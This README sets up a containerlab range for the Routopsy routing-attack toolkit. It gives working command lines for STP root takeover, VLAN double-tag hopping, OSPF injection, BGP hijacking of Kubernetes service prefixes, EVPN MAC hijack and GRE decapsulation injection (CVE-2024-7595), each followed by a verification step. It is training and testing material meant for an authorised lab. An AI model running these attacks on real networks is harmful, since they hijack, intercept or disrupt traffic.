# Routopsy range — the big lab

One enterprise-shaped containerlab topology that stands up **as many Routopsy
tracks as possible at once**, so you can roam a realistic network and attack
each zone instead of spinning up a separate single-protocol lab for every
technique. ~19 nodes; comfortable on a workstation and validated on a
Raspberry Pi 4 (give it ~60–90s to converge).

```
                         attacker container (scapy)          Docker host (FRR/keepalived engine)
       campus eth1 ───────────┐        dc eth3 ───┐   wan eth4 ─┐     clabrangecore          clabrangek8s
          │                    │          │        │      │      │     (10.10.10.254)        (10.50.50.254)
   acc-sw══dist-sw        (rogue VTEP)  spine RR   │   wan-sw    │        core1 core2          k8s-tor
   VRRP gw1, users        172.31.0.10   leaf1 leaf2│  wan-edge   │        OSPF + iBGP          k8s-node
   user20 on VLAN20                     dc-host1/2 │  branch-edge│        (AS 64500)           (AS 64512, Calico)
                                                     branch-host          service VIP 10.96.10.0/24
```

## Two attacker vantages (this matters)

Routopsy has two execution models, so the range gives you two footholds:

| Vantage | Runs | Attacks |
|---------|------|---------|
| **`attacker` container** | scapy / raw sockets, no Docker | `--stp-takeover`, `--vlan-hop`, `--gre-*`, `--evpn-*`, and every `--*-scan` |
| **the Docker host** | Routopsy's dockerised FRR/keepalived engine | `--protocol ospf\|bgp --inject/--hijack`, FHRP `--attack` (VIP takeover) |

The engine attacks deploy virtual routers via Docker, so they cannot run from
inside a container — they run from the Docker host over the **host bridges**
`clabrangecore` and `clabrangek8s` that `deploy.sh` creates, exactly as the
per-protocol `ospf/`, `bgp/` and `vrrp/` labs do. The scapy attacks run from the
in-topology `attacker` container (`docker exec … routopsy …`). The `--*-scan`
recon runs from either, but note passive BGP fingerprinting only sees the
session on a segment where the attacker observes the unicast (a host bridge, a
SPAN port, or an ARP-spoofed position) — multicast protocols (OSPF, VRRP, STP)
are seen from any port.

## Deploy

```bash
cd playground/containerlab/range
./deploy.sh        # loads vxlan+gre modules, creates the two host bridges, deploys
# ~60-90s to converge
```

`deploy.sh` prints the full attack menu. Inspect any router with
`sudo docker exec clab-routopsyrange-<node> vtysh -c "<cmd>"`, and render the
topology in a browser with `sudo containerlab graph -t routopsy-range.clab.yml`.

## The attacks, by zone

Shorthand used below:

```bash
A() { sudo docker exec clab-routopsyrange-attacker routopsy "$@"; }   # scapy vantage
# host vantage: run from routopsy-toolkit/ on the Docker host, e.g. sudo -E uv run routopsy …
```

### Campus / L2 + FHRP — `attacker` eth1

```bash
# STP root takeover: emit a superior BPDU; both switches re-root to us.
A --stp-scan     --interface eth1 --scan-timeout 8
A --stp-takeover --interface eth1 --scan-timeout 20
#   proof: sudo docker exec clab-routopsyrange-dist-sw cat /sys/class/net/br0/bridge/root_id
#          flips from 7000.<dist-sw> to 0000.<attacker>

# 802.1Q double-tag hop from native VLAN 1 into VLAN 20:
A --vlan-hop --interface eth1 --vlan-native 1 --vlan-target 20 \
             --vlan-target-ip 10.0.20.10 --vlan-src-ip 10.0.20.66 --vlan-count 6
#   proof: tcpdump on user20 (VLAN 20) logs the echo from 10.0.20.66 — a subnet
#          the attacker has no route to.

# FHRP: detect the VRRP gateway (group 51, prio 150, no auth):
A --protocol vrrp --interface eth1 --scan --count 5
# VIP takeover is an engine attack -> run from the host (see vrrp/ lab), or use
# the dedicated vrrp/ lab for the full keepalived takeover.
```

### Routing core (DRP) — Docker host over `clabrangecore` (10.10.10.254)

```bash
sudo -E uv run routopsy --protocol ospf --interface clabrangecore --scan
sudo -E uv run routopsy --protocol ospf --interface clabrangecore --inject 10.66.66.0/24 --target 10.10.10.1
sudo -E uv run routopsy --protocol bgp  --interface clabrangecore --scan --scan-timeout 20
#   proof: sudo docker exec clab-routopsyrange-core1 vtysh -c "show ip route 10.66.66.0/24"
```

### DC fabric — VXLAN + EVPN — `attacker` eth3

```bash
# Data-plane view, then the EVPN control plane:
A --vxlan-scan  --interface eth3
A --evpn-scan   172.31.0.9 --evpn-asn 65000 --evpn-local-ip 172.31.0.10 --evpn-router-id 10.200.0.66

# Type-2 MAC hijack of dc-host2 (surgical; add --evpn-sticky for a fabric-wide freeze):
MAC=$(sudo docker exec clab-routopsyrange-dc-host2 cat /sys/class/net/eth1/address)
A --evpn-hijack 172.31.0.9 --evpn-asn 65000 --evpn-local-ip 172.31.0.10 \
    --evpn-router-id 10.200.0.66 --evpn-victim-mac "$MAC" --evpn-vtep 10.200.0.66 \
    --evpn-vni 10100 --evpn-mobility-seq 10 --evpn-hold-time 60
#   proof (while it holds): sudo docker exec clab-routopsyrange-leaf1 \
#     vtysh -c "show evpn mac vni 10100 mac $MAC"
#     Remote VTEP flips 10.200.0.2 (leaf2) -> 10.200.0.66 (attacker), Remote Seq 10.
#     On drop, Routopsy withdraws and the fabric reverts to leaf2 cleanly.
```

### WAN / SD-WAN — GRE decap injection (VU#199397) — `attacker` eth4

```bash
A --gre-scan   172.31.31.2 --interface eth4 --gre-overlay 10.30.20.0/24 --scan-timeout 3
#   -> "172.31.31.2 decapsulates unvalidated GRE (CVE-2024-7595)"
A --gre-inject 172.31.31.2 --interface eth4 --gre-inner-target 10.30.20.11 --gre-count 3 --gre-listen 3
#   -> "Live foothold: 10.30.20.11 replied" — spoofed traffic past the perimeter.
A --gre-connect 172.31.31.2 --interface eth4 --gre-route 10.30.20.1/32   # then peer BGP over the tunnel
```

This is the SD-WAN / cloud-fabric data-plane attack: a branch edge that
decapsulates GRE from any source (the Transit-Gateway / tunnel-to-cloud pattern)
lets an off-path attacker on the underlay inject into the site behind it.

### k8s / cloud — CNI BGP — Docker host over `clabrangek8s` (10.50.50.254)

```bash
sudo -E uv run routopsy --protocol bgp --interface clabrangek8s --scan --scan-timeout 20
#   -> flags k8s-node AS 64512 as "Calico's default ASN" (a likely cluster node)
sudo -E uv run routopsy --protocol bgp --interface clabrangek8s --hijack 10.96.10.0/24 --target 10.50.50.1
#   -> injects more-specifics (10.96.10.0/25, .128/25) of the service VIP; longest-prefix
#      match always wins, so the ToR sends the LoadBalancer/service traffic to us.
```

## What the clean range looks like (sanity checks)

```bash
P=clab-routopsyrange
sudo docker exec $P-core1  vtysh -c "show ip ospf neighbor"        # core2 Full, iBGP Established
sudo docker exec $P-leaf1  vtysh -c "show bgp l2vpn evpn summary"  # spine Established, VNI 10100
sudo docker exec $P-wan-edge vtysh -c "show ip ospf neighbor"      # branch-edge Full over tun0
sudo docker exec $P-k8s-tor vtysh -c "show ip bgp"                 # 10.96.10.0/24 from AS 64512
```

## Tear down

```bash
./destroy.sh    # destroys the lab and removes the two host bridges
```

## Isolating a single track

The range is deliberately broad. To drill one technique with less to run, the
per-protocol labs beside this one (`ospf/`, `bgp/`, `evpn/`, `gre/`, `stp/`,
`vlan/`, `vrrp/`, `vxlan/`, …) each stand up just that scenario, and each has its
own WALKTHROUGH.

> Only run this against networks you are authorised to test. Every adjacency in
> the range is intentionally unauthenticated; several attacks (STP takeover,
> EVPN sticky hijack, FHRP takeover) are disruptive by design.
